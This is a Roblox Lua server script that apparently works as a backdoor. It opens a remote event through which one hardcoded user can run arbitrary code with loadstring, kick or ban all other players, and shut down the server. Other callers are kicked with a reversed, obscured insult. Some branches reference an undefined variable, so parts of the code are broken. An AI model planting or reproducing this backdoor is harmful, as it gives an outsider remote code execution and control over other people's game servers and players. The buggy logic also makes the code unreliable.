local __USERID = WildHub.UserId
local RM = Instance.new("RemoteEvent")
RM:SetAttribute("WHP:Remote", true)

local Players = game:GetService("Players")

local function find_plr(n)
    n = n:lower()
    for i, v in pairs(Players:GetPlayers()) do
        local k = v.Name:lower()
        local dn = v.DisplayName:lower()
        if k==n or dn==n or k:find(n) or dn:find(n) then
            return v
        end
    end
end

local banned_players = {}
Players.PlayerAdded:Connect(function(a)
    local b = banned_players[a.Name]
    if b then
        a:Kick("Ban: " .. b.Reason)
    end
end)

RM.OnServerEvent:Connect(function(player, _type, args)
    if player.UserId ~= __USERID then player:Kick(("teeF owT - flesruoY kc*F oG"):reverse()) return end

    if _type == "loadstring" then
        loadstring(args.Source)()
    end

    if _type == "command" then
        local command = args.Command
        local cargs = args.CommandArgs

        if command == "Kick" then
            if CommandArgs.Player == "All" then
                for i, v in pairs(Players:GetPlayers()) do
                    v:Kick(cargs.Reason)
                end
            elseif CommandArgs.Player == "Others" then
                for i, v in pairs(Players:GetPlayers()) do
                    if v.UserId ~= __USERID then
                        v:Kick(cargs.Reason)
                    end
                end
            else
                local plr = find_plr(CommandArgs.Player)
                if plr then
                    plr:Kick(cargs.Reason)
                end
            end
        elseif command == "Ban" then
            if CommandArgs.Player == "Others" then
                for i, v in pairs(Players:GetPlayers()) do
                    if v.UserId ~= __USERID then
                        banned_players[v.Name] = {Reason = cargs.Reason}
                        v:Kick("Ban:" .. cargs.Reason)
                    end
                end
            else
                local plr = find_plr(CommandArgs.Player)
                if plr then
                    banned_players[plr.Name] = {Reason = cargs.Reason}
                    plr:Kick("Ban: " .. cargs.Reason)
                end
            end
        elseif command == "Shutdown" then
            for i, v in pairs(Players:GetPlayers()) do
                v:Kick("Server shutdown: " .. cargs.Reason)
            end
        end
    end
end) 
